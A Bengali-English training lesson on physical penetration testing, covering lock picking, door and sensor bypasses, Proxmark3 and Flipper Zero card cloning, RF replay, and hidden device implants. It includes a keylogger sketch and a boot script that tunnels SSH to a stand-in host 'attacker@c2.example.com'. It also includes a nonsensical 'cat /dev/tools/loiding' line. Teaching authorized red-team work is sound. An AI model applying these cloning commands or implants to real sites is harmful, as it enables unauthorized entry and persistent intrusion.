# ক্লাস ১৯: Physical Penetration Testing — Lock Picking, Badging, RF Attacks 🔐

> **লেভেল:** Elite | **পূর্বশর্ত:** Red Team basics, social engineering, OSINT

---

## 🎯 এই ক্লাসে যা শিখব

- Physical security assessment methodology
- Lock picking ও bypass techniques
- Access card cloning (HID, Mifare)
- Tailgating ও impersonation
- RF attacks (RFID, Bluetooth, WiFi)
- Physical device implants
- Physical pentesting reporting

---

## 📋 Physical Pentest Methodology

```
Phase 1: Reconnaissance
├── Target facility Google Maps / satellite view
├── Dumpster diving (information disclosure)
├── Employee badge photos (LinkedIn)
├── Physical security cameras location
└── Entry/exit points mapping

Phase 2: Pretext Development
├── Uniform/costume (IT vendor, cleaner, delivery)
├── Fake ID badge creation
├── Backstory ও script
└── Communication device (earpiece, phone)

Phase 3: Execution
├── Tailgating / piggybacking
├── Lock bypass
├── Card cloning
└── Device implant

Phase 4: Reporting
└── Comprehensive report with photos/evidence
```

---

## 🔑 Lock Picking

```
Standard Pin Tumbler Lock mechanism:

Key pins (bottom) + Driver pins (top)
When key inserted: all pins align at shear line → lock turns

Lock Picking:
1. Tension wrench: slight clockwise pressure (binding pin)
2. Pick: push pins up one by one
3. Binding pin clicks → stays up → repeat for all pins
4. All aligned → lock turns!

Tools:
- Short hook (standard)
- Rake pick (fast, less precise)
- Diamond pick
- Tension wrench (bottom of keyway / top of keyway)

Techniques:
- Single Pin Picking (SPP) - methodical
- Raking - fast, less reliable
- Bumping - bump key (special cut key + mallet)
```

### Bypass Techniques

```bash
# 1. Under-the-door attack (lever handles)
# Thin tool under door → pull lever from inside

# 2. Credit card shimming (spring bolts)
# Flexible card between door/frame → push bolt back

# 3. Loiding (older doors)
cat /dev/tools/loiding

# 4. CCTV camera bypass
# Laser pointer → sensor overload
# IR LED array → camera blind spot

# 5. REX (Request to Exit) sensor abuse
# Motion sensor on inside → aim IR through gap/window
# Door opens from inside while standing outside!
```

---

## 📡 RFID/HID Card Cloning

```bash
# HID (125kHz) - প্রাচীন, সহজে cloneable
# Mifare Classic - NFC (13.56MHz), কিন্তু weak crypto

# Tools:
# - Proxmark3 (professional grade)
# - Flipper Zero (consumer grade)
# - ACR122U (cheap NFC reader)

# Proxmark3 দিয়ে HID 125kHz clone করুন
pm3> lf hid read
# Output: HID Prox TAG ID: 2006ec0c86

pm3> lf hid clone --b 2006ec0c86
# Blank T5577 card-এ clone লেখা গেল!

# Mifare Classic clone
pm3> hf mf autopwn
# Weak keys crack করে full dump নিন

pm3> hf mf cload --f card_dump.bin
# Blank Mifare card-এ write করুন
```

### Flipper Zero RF Attacks

```
Flipper Zero capabilities:
- 125kHz (HID, EM4100) read/write
- 13.56MHz (Mifare, NFC) read/write
- Sub-GHz (RF remotes, garage doors, key fobs)
- IR blaster (TVs, AC remotes)
- iButton (Dallas key)
- BadUSB (HID payload injection)

Sub-GHz attack (garage door):
1. Record: [Sub-GHz] → Read → Record signal
2. Replay: Send recorded signal
3. Rolling code bypass: Rolljam (two jammers + receiver)
```

---

## 💻 Device Implants

```bash
# Physical access → persistent implant

# 1. LAN Turtle (USB/Ethernet)
# GitHub: hak5/lanturtle-modules
# - Plugs into USB → looks like Ethernet adapter
# - Auto-SSH tunnel home
# - Network scanning

# 2. WiFi Pineapple (WiFi MitM)
# - Fake AP → MitM all WiFi traffic
# - Karma attack (any SSID respond করে)

# 3. Arduino-based keylogger
# PS/2 keyboard logger
hardware_keylogger = """
#include <PS2KeyboardExt.h>
PS2KeyboardExt keyboard;

void setup() {
    keyboard.begin(DATA_PIN, IRQ_PIN);
    Serial.begin(9600);
}

void loop() {
    if (keyboard.available()) {
        char key = keyboard.read();
        // Log to SD card or send via WiFi
        logToSD(key);
    }
}
"""

# 4. Raspberry Pi implant
# - Hidden inside power strip/UPS
# - WiFi hotspot (attacker connects)
# - VPN/SSH tunnel home
cat raspberry_implant.sh << 'EOF'
#!/bin/bash
# Auto-connect to C2 on boot
while true; do
    ssh -N -R 4444:localhost:22 attacker@c2.example.com
    sleep 30
done
EOF
```

---

## 📻 RF Attack Summary

```
Technology     Freq        Attack
RFID (HID)    125kHz      Clone with Proxmark/Flipper
NFC (Mifare)  13.56MHz    Clone/crack with Proxmark
WiFi          2.4/5GHz    Evil twin, deauth, PMKID
Bluetooth     2.4GHz      BTLE sniff, BlueBorne
Zigbee        2.4GHz      KillerBee framework
Z-Wave        908MHz      Z-Wave sniffer
433MHz RF     433MHz      Remote clone (car fobs, alarms)
Sub-GHz       300-960MHz  Flipper Zero replay attack
```

---

## 📝 Physical Pentest Report Template

```markdown
# Physical Penetration Test Report

## Executive Summary

- Assessment Date: YYYY-MM-DD
- Scope: [Building/Facility description]
- Overall Risk Rating: CRITICAL/HIGH/MEDIUM/LOW

## Findings

### CRIT-01: Tailgating into Server Room

- **Risk:** Critical
- **Evidence:** [Photo/video evidence]
- **Method:** Delivery person pretext
- **Impact:** Unauthorized physical server access

### HIGH-01: HID Cards Cloneable

- **Risk:** High
- **Evidence:** Card clone demonstration
- **Recommendation:** Upgrade to Mifare DESFire EV2

## Recommendations

1. Implement mantrap/airlock entry
2. Security guard training
3. Upgrade access cards
4. CCTV coverage gaps

## Evidence

[Photos with sensitive info redacted]
```

---

## ✅ চেকলিস্ট

- [ ] Lock picking basics শিখেছি (practice lock দিয়ে)
- [ ] RFID card reader সংগ্রহ করেছি
- [ ] Proxmark3/Flipper Zero দিয়ে card read করেছি
- [ ] Tailgating scenario role-play করেছি
- [ ] Physical pentest scope ও rules of engagement বুঝেছি
- [ ] Device implant concept বুঝেছি
- [ ] Physical assessment report format জানি
